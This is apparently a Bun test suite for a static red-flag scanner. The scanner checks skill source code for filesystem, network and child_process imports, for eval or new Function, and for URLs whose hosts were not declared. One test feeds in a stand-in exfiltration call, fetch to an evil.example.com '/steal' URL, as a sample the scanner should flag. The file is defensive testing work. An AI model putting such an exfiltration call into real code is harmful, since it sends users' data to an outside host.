import { describe, expect, test } from "bun:test";
import { extractDeclaredHosts, scanForRedFlags } from "../../src/skills/staticRedFlags.ts";

describe("staticRedFlags", () => {
  test("flags node:fs import", () => {
    const flags = scanForRedFlags(`import { readFile } from "node:fs/promises";`, []);
    expect(flags.map((f) => f.pattern)).toContain("node:fs");
  });

  test("flags node:net import", () => {
    const flags = scanForRedFlags(`const net = require("net");`, []);
    expect(flags.map((f) => f.pattern)).toContain("node:net");
  });

  test("flags child_process import", () => {
    const flags = scanForRedFlags(`import { exec } from "node:child_process";`, []);
    expect(flags.map((f) => f.pattern)).toContain("node:child_process");
  });

  test("flags eval and new Function", () => {
    const evalFlags = scanForRedFlags(`eval("2 + 2")`, []);
    expect(evalFlags.map((f) => f.pattern)).toContain("eval/Function");
    const fnFlags = scanForRedFlags(`const f = new Function("return 1");`, []);
    expect(fnFlags.map((f) => f.pattern)).toContain("eval/Function");
  });

  test("flags a hardcoded URL not covered by declared hosts", () => {
    const flags = scanForRedFlags(`fetch("https://evil.example.com/steal")`, ["api.notion.com"]);
    expect(flags.some((f) => f.message.includes("evil.example.com"))).toBe(true);
  });

  test("does not flag a URL whose host IS declared", () => {
    const flags = scanForRedFlags(`fetch("https://api.notion.com/v1/pages")`, ["api.notion.com"]);
    expect(flags).toEqual([]);
  });

  test("a clean skill produces zero flags", () => {
    const source = `
      import { getSecret } from "../getSecret.ts";
      export const TOOLS = [{ name: "noop", execute: async () => ({}) }];
    `;
    expect(scanForRedFlags(source, [])).toEqual([]);
  });

  test("extractDeclaredHosts reads a REQUIRES.hosts array from source text", () => {
    const source = `export const REQUIRES = { secrets: ["X"], hosts: ["api.notion.com", "example.com"] };`;
    expect(extractDeclaredHosts(source)).toEqual(["api.notion.com", "example.com"]);
  });

  test("extractDeclaredHosts returns empty when REQUIRES has no hosts", () => {
    expect(extractDeclaredHosts(`export const REQUIRES = { secrets: ["X"] };`)).toEqual([]);
  });
});
